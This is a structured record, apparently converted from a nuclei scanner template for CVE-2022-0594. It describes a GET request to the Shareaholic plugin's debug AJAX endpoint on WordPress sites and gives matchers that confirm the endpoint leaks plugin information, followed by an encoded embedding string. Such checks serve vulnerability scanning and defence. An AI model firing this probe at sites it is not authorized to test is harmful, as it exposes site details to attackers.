# Slot: fb0d6a0f7d8b1bd4
## Domain
security/nuclei/medium

## Invariant
WordPress Shareaholic <9.7.6 - Information Disclosure

## Context
tags: cve, cve2022, wordpress, wp, wp-plugin, exposure, wpscan, shareaholic, vuln
cwe: CWE-863
provenance: nuclei-templates/http/cves/2022/CVE-2022-0594.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/wp-admin/admin-ajax.php?action=shareaholic_debug_info']

## Gate
- word part=body values=['plugin_version', 'shareaholic_server_reachable'] cond=and
- word part=header values=['application/json'] cond=or
- status part=body values=[200] cond=or

## Embedding
AO34ARH5///2/g37Cwf+E/cA9foO/Ab59frz+vXSAO34/BMP+/3sFPwO+fwC9wb9Bf0Q8vkM+/0XC+wLBQfREgUX/e74//QFCxMOBQbv//bzD/n1DPQHCxj5+uUb/eUAGvjuf+8Q/vURAPH7CAAJ+RTgAf0N+wAC/AQbDfwMCxITGAkUCgIB+wj9I//0Bvfr9h7zDv/y+Rjq+vsJDAD/DAT/8C/23wYLC/AD+/78/vr9FQkJ+vLwFPwE4gAXGvXt2gL/CPYBCO4SBvIH4QgA9wr3/wj4DPIA8xQVD/r395zxAgrr7gQD9AkdFfbkAAEk8/gF/vD/9xcGJBP++ggG/c75/vP15QH9BvviD/sBAgcEEAoFCg/5+/74/AT9/fP+/AD1KvvqHvr6Aw3z9PkLCf8IE/0W/AEXA/7q7eEK+6P+DBD79xHj5fn+DvUHCQ0DA/4J9Po2EPP4Bxv/B/IHCP3+BvwDAvcBCff5AeYI/RAHDgEL/wcAB/T6BgIB/Rn6

## Metadata
- source: marked
- severity: medium
